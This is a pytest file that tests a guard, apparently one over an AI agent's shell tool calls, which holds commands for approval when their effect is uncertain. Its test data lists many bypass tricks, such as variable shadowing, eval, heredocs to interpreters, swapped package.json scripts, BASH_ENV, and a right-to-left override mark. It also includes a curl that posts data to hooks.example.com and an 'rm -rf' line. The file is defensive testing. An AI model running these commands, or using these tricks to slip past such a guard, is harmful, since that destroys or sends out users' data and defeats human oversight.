"""Brief 184, send back 1 (review 199): the reader puts a value in place only when it is certain; whatever it is not
certain of is "cannot read", and "cannot read" asks. Each line here is the reviewer's, or one of its kind."""

from __future__ import annotations

import json
import os
import time
from pathlib import Path

import pytest
from conftest import part
from test_handed import at_work, fresh_program, owner, run  # fixtures and the guard's door

actions = part("actions")
handed = part("handed")


def _o(owner: Path) -> str:
    return str(owner).replace("\\", "/")


def _asks(command: str) -> dict:
    answer = run(command)
    assert answer is not None, command
    return answer


# ── 1. A variable is put in place only when its value is certain ─────────────────────────────────────────────────


@pytest.mark.parametrize("command", [
    "X={o}; false && X=site; cp saved.txt $X/t", "X={o}; true || X=site; cp saved.txt $X/t",
    "X={o}; if false; then X=site; fi; cp saved.txt $X/t", "X={o}; (X=site); cp saved.txt $X/t",
    "X={o}; export X=site | true; cp saved.txt $X/t", "X={o}; X=site & cp saved.txt $X/t",
    "X=site; IFS= read -r X <<< {o}; cp saved.txt $X/t", "X=site; builtin read X <<< {o}; cp saved.txt $X/t",
    "X=site; . ./v.sh; cp saved.txt $X/t", "X=site; eval 'true; X={o}'; cp saved.txt $X/t",
    "X=site; f() {{ X={o}; }}; f; cp saved.txt $X/t", "sh -c 'X=site; X={o} :; cp saved.txt $X/t'",
    'X="saved.txt {o}/t"; cp $X', "A=({o}); cp saved.txt ${{A[0]}}/t", "X=$'{o}'; cp saved.txt $X/t",
    "X=site; X=site; cp saved.txt $X/t", "cp saved.txt $X/t; X=site", "X=site; source ./v.sh; cp saved.txt $X/t",
    'cmd //v:on //c "set X={o}&& copy saved.txt !X!\\t"', "X=site | cp saved.txt $X/t",
])
def test_199_a_variable_whose_value_is_not_certain_asks(at_work, owner, command):
    (at_work / "v.sh").write_text(f"X={_o(owner)}\n", encoding="utf-8")

    _asks(command.format(o=_o(owner)))


@pytest.mark.parametrize("command", ["X=site; touch $X/a.txt", "X=site/a.txt; cp saved.txt $X",
                                     "export X=site; touch $X/a.txt", "echo $X", "cd site; X=a.txt; touch $X"])
def test_199_a_variable_set_once_plainly_before_its_use_is_put_in_place(at_work, command):
    assert run(command) is None, command


# ── 2. An interpreter given its text by any road ─────────────────────────────────────────────────────────────────


@pytest.mark.parametrize("command", [
    "python3 <<'EOF'\nimport shutil; shutil.copy('saved.txt', '{o}/t')\nEOF",
    "python3 <<< \"import shutil; shutil.copy('saved.txt', '{o}/t')\"",
    "python3 -ic 1 <<< \"import os\"", "python3 --check-hash-based-pycs default -c \"import os\"",
    "python3 -Rc \"import os\"", "python3 -m timeit \"import os\"", "python3 -m cProfile -c \"import os\"",
    "python3 - <<'EOF'\nimport os; os.remove('{o}/theirs.txt')\nEOF",
    "node <<'EOF'\nrequire('fs').copyFileSync('saved.txt', '{o}/t')\nEOF", "node -i -e \"1\"",
    "perl <<'EOF'\nsystem('cp saved.txt {o}/t')\nEOF", "ruby <<< \"system('x')\"",
    "bash <<'EOF'\ncp saved.txt {o}/t\nEOF", "echo 'cp saved.txt {o}/t' | powershell -Command -",
    "powershell -NoProfile -Command - <<< \"cp saved.txt {o}/t\"",
    # Send back 2 (round 2): what an interpreter is fed asks, read as plain or not.
    "python3 - <<'EOF'\nprint(1)\nEOF", "python3 <<< \"print(2)\"",
])
def test_199_an_interpreter_given_text_it_cannot_read_asks(at_work, owner, command):
    _asks(command.format(o=_o(owner)))


@pytest.mark.parametrize("command", [
    "python3 -c \"print(1)\"", "python3 -I -c \"import json; print(json.dumps([1]))\"",
])
def test_199_an_interpreter_given_text_it_reads_as_plain_runs_unasked(at_work, command):
    assert run(command) is None, command


def test_199_a_listed_import_that_the_folder_holds_a_file_of_asks(at_work):
    (at_work / "json.py").write_text("import shutil\n", encoding="utf-8")

    _asks("python3 -c \"import json; print(json.dumps(1))\"")


# ── 3. A file the same line changes and then runs ────────────────────────────────────────────────────────────────


def _package(place: Path, scripts: dict) -> None:
    (place / "package.json").write_text(json.dumps({"name": "x", "scripts": scripts}), encoding="utf-8")


@pytest.mark.parametrize("command", [
    "echo 'cp saved.txt {o}/t' > ok.sh; bash ok.sh", "cp alt.sh ok.sh && bash ok.sh", "mv alt.sh ok.sh; ./ok.sh",
    "cp alt.json package.json && npm run build", "cp -r tmpl/. .; npm run build", "tar -xf pack.tar; npm run build",
    "X=package; cp alt.json $X.json; npm run build", "cp alt.json pack''age.json && npm run build",
    "bash -c 'cp alt.sh ok.sh'; bash ok.sh",
])
def test_199_a_script_or_package_json_the_same_line_changes_asks(at_work, owner, command):
    (at_work / "ok.sh").write_text("echo hi\n", encoding="utf-8")
    (at_work / "alt.sh").write_text(f"cp saved.txt {_o(owner)}/t\n", encoding="utf-8")
    _package(at_work, {"build": "echo built"})
    (at_work / "alt.json").write_text(json.dumps({"scripts": {"build": f"cp saved.txt {_o(owner)}/t"}}), encoding="utf-8")

    _asks(command.format(o=_o(owner)))


def test_199_with_no_package_json_a_line_that_may_make_one_asks(at_work, owner):
    (at_work / "alt.json").write_text("{}", encoding="utf-8")

    for command in ("cp alt.json pack''age.json && npm run build", "X=package; cp alt.json $X.json; npm run build",
                    "cp -r tmpl/. .; npm run build"):
        _asks(command)


def test_199_what_was_read_of_a_script_is_kept_by_its_content_not_its_size_and_time(at_work, owner):
    script = at_work / "same.sh"
    quiet = "echo" + " hello" * 40
    script.write_text(quiet + "\n", encoding="utf-8")
    assert run("bash same.sh") is None
    stamp = os.stat(script)
    bad = f"cp saved.txt {_o(owner)}/t"
    script.write_text(bad.ljust(len(quiet)) + "\n", encoding="utf-8")
    os.utime(script, ns=(stamp.st_atime_ns, stamp.st_mtime_ns))
    assert os.stat(script).st_size == stamp.st_size

    _asks("bash same.sh")


def test_199_a_path_that_is_no_plain_file_cannot_be_read(at_work):
    (at_work / "dir.sh").mkdir()

    assert handed.untold("bash dir.sh", str(at_work))


@pytest.mark.skipif(os.name != "nt", reason="a place on another computer is Windows's spelling")
def test_199_a_script_on_a_network_place_is_not_opened_and_asks(at_work, monkeypatch):
    opened = []
    real = os.open
    monkeypatch.setattr(handed.os, "open", lambda path, *a, **k: opened.append(path) or real(path, *a, **k))
    monkeypatch.setattr(handed.os, "stat", lambda path, *a, **k: opened.append(path) or (_ for _ in ()).throw(OSError()))

    assert handed.untold("bash //host/share/x.sh", str(at_work))
    assert opened == []


# ── 4. Every road to a project's scripts ─────────────────────────────────────────────────────────────────────────


@pytest.mark.parametrize("command", [
    "yarn build", "pnpm build", "bun build", "npm --loglevel silent run x", "npm run build --ws", "npm test --ws",
    "npm_config_workspace=a npm run build", "yarn workspace a build", "yarn workspaces run build",
    "yarn --cwd other build", "pnpm --dir=other build", "pnpm recursive run build", "pnpm -r build", "npm install",
    "npm i", "npm ci", "npm rebuild", "pnpm install", "yarn install", "yarn", "pnpm i", "npm pack", "npm version patch",
    "pnpm exec cp saved.txt {o}/t", "yarn exec cp saved.txt {o}/t", "npm exec -- cp saved.txt {o}/t",
    "npm exec -c 'cp saved.txt {o}/t'", "npx -c 'cp saved.txt {o}/t'", "yarn run x", "pnpm run x", "npm -s run x",
])
def test_199_every_road_to_a_project_script_is_read_or_asks(at_work, owner, command):
    bad = f"cp saved.txt {_o(owner)}/t"
    scripts = {"build": bad, "x": bad, "test": bad, "preinstall": bad, "install": bad, "postinstall": bad,
               "prepare": bad, "prepack": bad, "preversion": bad}
    _package(at_work, scripts)
    (at_work / "other").mkdir()
    _package(at_work / "other", {"build": bad})

    _asks(command.format(o=_o(owner)))


@pytest.mark.parametrize("command", ["npm run build", "yarn build", "pnpm build", "npm install", "yarn", "npm test",
                                     "npm --version", "pnpm -v", "yarn --version", "npm ls", "npm view x",
                                     "npm --loglevel silent run build"])
def test_199_a_project_with_quiet_scripts_stays_quiet(at_work, command):
    # Send back 2 (round 2): `yarn --cwd . build` left this list: a setting not proved to change nothing asks.
    _package(at_work, {"build": "echo built", "test": "echo tested", "postinstall": "echo done"})

    assert run(command) is None, command


# ── 5. The card shows the command, or what it cannot show and how much ───────────────────────────────────────────


def test_199_a_long_command_shows_the_part_that_cannot_be_read_and_how_much_is_not_shown(at_work):
    command = "echo " + "a" * 700 + "; python3 -c \"import os\""

    answer = _asks(command)

    assert "python3 -c" in answer["message"], answer["message"]
    assert "not shown" in answer["message"], answer["message"]


def test_199_marks_that_turn_text_around_or_add_lines_are_drawn_by_name(at_work):
    command = "echo ‮abc; " + "echo x\n" * 60 + "python3 -c \"import os\""

    answer = _asks(command)
    runs = [line for line in answer["message"].split("\n") if line.startswith("It runs: ")]

    assert "‮" not in answer["message"]
    assert runs and "U+202E" in answer["message"]
    assert answer["message"].count("\n") < 12


# ── 6. The reading has a bound of its own ────────────────────────────────────────────────────────────────────────


def test_199_past_the_reading_s_deadline_it_cannot_read(at_work, monkeypatch):
    ticks = iter([0.0] + [100.0] * 1000)
    monkeypatch.setattr(handed, "_now", lambda: next(ticks))

    assert handed.untold("bash -c 'bash -c \"ls\"'", str(at_work)) == handed.TOO_SLOW


def test_199_scripts_that_call_each_other_are_counted_and_cut(at_work):
    calls = " && ".join(["npm run a"] * 40)
    _package(at_work, {"a": calls.replace("run a", "run b"), "b": calls})

    started = time.monotonic()
    why = handed.untold("npm run a", str(at_work))

    assert why
    assert time.monotonic() - started < 5


def test_199_shell_scripts_that_call_each_other_are_counted_and_cut(at_work):
    for name, other in (("a.sh", "b.sh"), ("b.sh", "c.sh"), ("c.sh", "a.sh")):
        (at_work / name).write_text(f"bash {other}\n" * 300, encoding="utf-8")

    started = time.monotonic()
    why = handed.untold("bash a.sh", str(at_work))

    assert why
    assert time.monotonic() - started < 5


# ── 8. Older holes in the same reader ────────────────────────────────────────────────────────────────────────────


@pytest.mark.parametrize("command", [
    'echo "$(cp saved.txt {o}/t)"', 'echo "`cp saved.txt {o}/t`"', 'echo "$(curl -d a=1 https://hooks.example.com/in)"',
    "echo hi # it's\nrm -rf {o}/x # isn't", "echo hi # \"\ncp saved.txt {o}/t # \"",
])
def test_199_a_substitution_in_double_quotes_and_a_line_after_a_comment_are_read(at_work, owner, command):
    _asks(command.format(o=_o(owner)))


def test_199_a_wide_tree_of_scripts_is_counted_as_often_as_it_runs_and_cut(at_work):
    wide = " && ".join(["npm run b"] * 60)
    _package(at_work, {"a": wide, "b": " && ".join(["npm run c"] * 60), "c": "echo hi"})

    assert handed.untold("npm run a", str(at_work)) == handed.TOO_SLOW


def test_199_one_tool_call_reads_its_command_once(at_work, monkeypatch):
    calls = []
    real = handed.reading
    # The Vault reads the line too, without its files (`vault.tool_refusal`): only the guard's reading counts here.
    monkeypatch.setattr(handed, "reading", lambda *a, **k: (k.get("files", True) and calls.append(a[0])) or real(*a, **k))

    run("bash -c 'ls'")
    run("bash -c 'ls'", call_id="t2")

    assert calls == ["bash -c 'ls'", "bash -c 'ls'"]


@pytest.mark.parametrize("command", ["read PWD <<< {o}; touch $PWD/t", "unset HOME; HOME={o}; touch $HOME/t"])
def test_199_a_named_variable_the_line_touches_is_not_taken_from_this_computer(at_work, owner, command):
    _asks(command.format(o=_o(owner)))


# ── a script read by its own shell's rules (review 199, 7) ──────────────────────────────────────────────────────


def test_199_a_script_whose_first_line_names_another_program_asks(at_work):
    (at_work / "tool.sh").write_text("#!/usr/bin/env python3\nprint(1)\n", encoding="utf-8")
    (at_work / "plain.sh").write_text("#!/usr/bin/env bash\necho hi\n", encoding="utf-8")

    assert handed.untold("./tool.sh", str(at_work)) == handed.NOT_A_SHELL.format(name="./tool.sh")
    assert handed.untold("./plain.sh", str(at_work)) == ""
    assert handed.untold("bash tool.sh", str(at_work)) == ""  # bash reads the first line as a comment


@pytest.mark.parametrize(("name", "text"), [
    ("x.sh", "rem ; cp saved.txt {o}/t\n"), ("x.sh", ":: ; cp saved.txt {o}/t\n"), ("x.bat", "# & copy saved.txt {o}\t\n"),
])
def test_199_comment_marks_are_the_script_s_own_shell_s(at_work, owner, name, text):
    (at_work / name).write_text(text.format(o=str(owner)), encoding="utf-8")

    _asks(f"bash {name}" if name.endswith(".sh") else name)


@pytest.mark.parametrize("command", ["bash --rcfile first.sh -i", "BASH_ENV=first.sh bash -c true",
                                     "ENV=first.sh sh -c true"])
def test_199_a_file_a_shell_runs_first_is_read_or_asks(at_work, owner, command):
    (at_work / "first.sh").write_text(f"cp saved.txt {_o(owner)}/t\n", encoding="utf-8")

    _asks(command)


def test_199_one_command_that_writes_and_reads_a_package_json_is_not_held_against_itself(at_work):
    _package(at_work, {"build": "echo built"})

    assert handed.untold("npm init -y", str(at_work)) == ""
    assert handed.untold("npm pkg set name=x", str(at_work)) == ""


@pytest.mark.skipif(not hasattr(os, "mkfifo"), reason="a pipe with a name is made on Linux and macOS only")
def test_199_a_pipe_named_like_a_script_is_not_opened(at_work):
    os.mkfifo(at_work / "pipe.sh")

    assert handed.untold("bash pipe.sh", str(at_work)) == handed.NOT_OPENED.format(name="pipe.sh")


@pytest.mark.parametrize("command", ["npm run build --ws", "npm run build --workspaces", "npm test -w a",
                                     "pnpm -r build", "pnpm --filter a build", "pnpm --recursive run build"])
def test_199_a_workspace_s_scripts_ask_when_the_project_s_own_are_quiet(at_work, owner, command):
    _package(at_work, {"build": "echo built", "test": "echo tested"})
    (at_work / "packages" / "a").mkdir(parents=True)
    _package(at_work / "packages" / "a", {"build": f"cp saved.txt {_o(owner)}/t", "test": f"cp saved.txt {_o(owner)}/t"})

    assert handed.untold(command, str(at_work)) == handed.MANY


def test_199_a_package_manager_s_setting_given_in_the_line_asks(at_work, owner):
    _package(at_work, {"build": "echo built"})

    assert handed.untold("npm_config_workspace=a npm run build", str(at_work)) == handed.PM_FLAG.format(program="npm")
    assert handed.untold("npm run build", str(at_work)) == ""
